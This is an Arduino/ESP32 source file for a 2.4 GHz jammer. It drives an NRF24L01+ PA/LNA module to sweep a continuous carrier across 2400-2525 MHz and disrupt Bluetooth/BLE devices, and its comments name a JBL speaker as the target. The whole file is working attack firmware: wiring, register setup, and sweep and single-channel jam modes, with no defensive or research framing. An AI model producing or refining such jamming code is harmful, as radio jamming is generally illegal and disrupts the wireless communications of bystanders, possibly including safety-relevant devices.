/*
 * nrf24_jammer.ino — 2.4 GHz continuous-carrier jammer on ESP32 DEVKIT v1.
 *
 * NRF24L01+ PA/LNA emits a continuous carrier on a channel in 2400-2525 MHz.
 * Sweeping the band raises the noise floor across Bluetooth / BLE. Effect on a
 * JBL BT speaker: stutter / dropouts at close range, intermittent at distance —
 * BT adaptive frequency hopping routes around narrowband carriers. Not a
 * guaranteed kill.
 *
 * Wiring (NRF24 -> ESP32 DEVKIT v1):
 *   GND->GND  VCC->3V3  CE->D12  CSN->D26  SCK->D14  MOSI->D13  MISO->VN(39)
 *   10 uF cap across NRF24 VCC-GND is mandatory for the PA/LNA version.
 */
#include <SPI.h>

static const int PIN_SCK = 14, PIN_MISO = 39, PIN_MOSI = 13, PIN_CSN = 26, PIN_CE = 12;

static const uint8_t R_REGISTER = 0x00, W_REGISTER = 0x20;
static const uint8_t CONFIG = 0x00, EN_AA = 0x01, SETUP_RETR = 0x04,
                     RF_CH = 0x05, RF_SETUP = 0x06, RPD = 0x09;
static const uint8_t PWR_UP = 0x02, PRIM_TX = 0x00, PRIM_RX = 0x01;
static const uint8_t RF_SETUP_MAX = 0x07;      // 2 Mbps, 0 dBm (PA/LNA -> ~+20)

// Jam mode — uncomment exactly one
#define JAM_MODE_SWEEP
// #define JAM_MODE_LOCK
static const int LOCK_CHANNEL = 40;            // 2440 MHz, common BT mid-band

static const int MAXCH = 126;                  // 0..125 -> 2400..2525 MHz

static SPISettings spiCfg(4000000, MSBFIRST, SPI_MODE0);

static void csn(bool hi) { digitalWrite(PIN_CSN, hi ? HIGH : LOW); }
static void ce(bool hi)  { digitalWrite(PIN_CE,  hi ? HIGH : LOW); }

static void writeReg(uint8_t reg, uint8_t val) {
  SPI.beginTransaction(spiCfg); csn(false);
  SPI.transfer(W_REGISTER | reg); SPI.transfer(val);
  csn(true); SPI.endTransaction();
}
static uint8_t readReg(uint8_t reg) {
  SPI.beginTransaction(spiCfg); csn(false);
  SPI.transfer(R_REGISTER | reg); uint8_t v = SPI.transfer(0xFF);
  csn(true); SPI.endTransaction();
  return v;
}

static void carrierOn(int ch) {
  writeReg(RF_CH, ch & 0x7F);
  writeReg(CONFIG, PWR_UP | PRIM_TX);
  delayMicroseconds(50);
  ce(true);
}

static void carrierOff() {
  ce(false);
  writeReg(CONFIG, 0x00);
}

void setup() {
  Serial.begin(115200);
  delay(300);
  pinMode(PIN_CSN, OUTPUT); csn(true);
  pinMode(PIN_CE, OUTPUT);  ce(false);
  SPI.begin(PIN_SCK, PIN_MISO, PIN_MOSI, PIN_CSN);

  Serial.println("\nNRF24 jammer");
  writeReg(CONFIG, 0x00); delay(5);
  writeReg(EN_AA, 0x00);
  writeReg(SETUP_RETR, 0x00);
  writeReg(RF_SETUP, RF_SETUP_MAX);

  writeReg(RF_CH, 0x4C);
  uint8_t rb = readReg(RF_CH);
  Serial.printf("RF_CH readback = 0x%02X (expected 0x4C)\n", rb);
  if (rb != 0x4C) {
    Serial.println(">> NO NRF24. Check 3V3, GND, cap. MOSI=D13 MISO=VN(39) CSN=D26 CE=D12.");
    return;
  }
  Serial.println(">> NRF24 OK. Starting jammer.");
}

void loop() {
  static uint32_t t0 = 0;

#ifdef JAM_MODE_LOCK
  carrierOn(LOCK_CHANNEL);
  delay(20);
  carrierOff();
  delayMicroseconds(200);
  return;
#endif

  // SWEEP
  for (int ch = 0; ch < MAXCH; ch++) {
    carrierOn(ch);
    delayMicroseconds(400);
    carrierOff();
  }

  static int sweeps = 0;
  sweeps++;
  uint32_t now = millis();
  if (now - t0 > 1000) {
    t0 = now;
    Serial.printf("sweeps/sec = %d\n", sweeps);
    sweeps = 0;
  }
}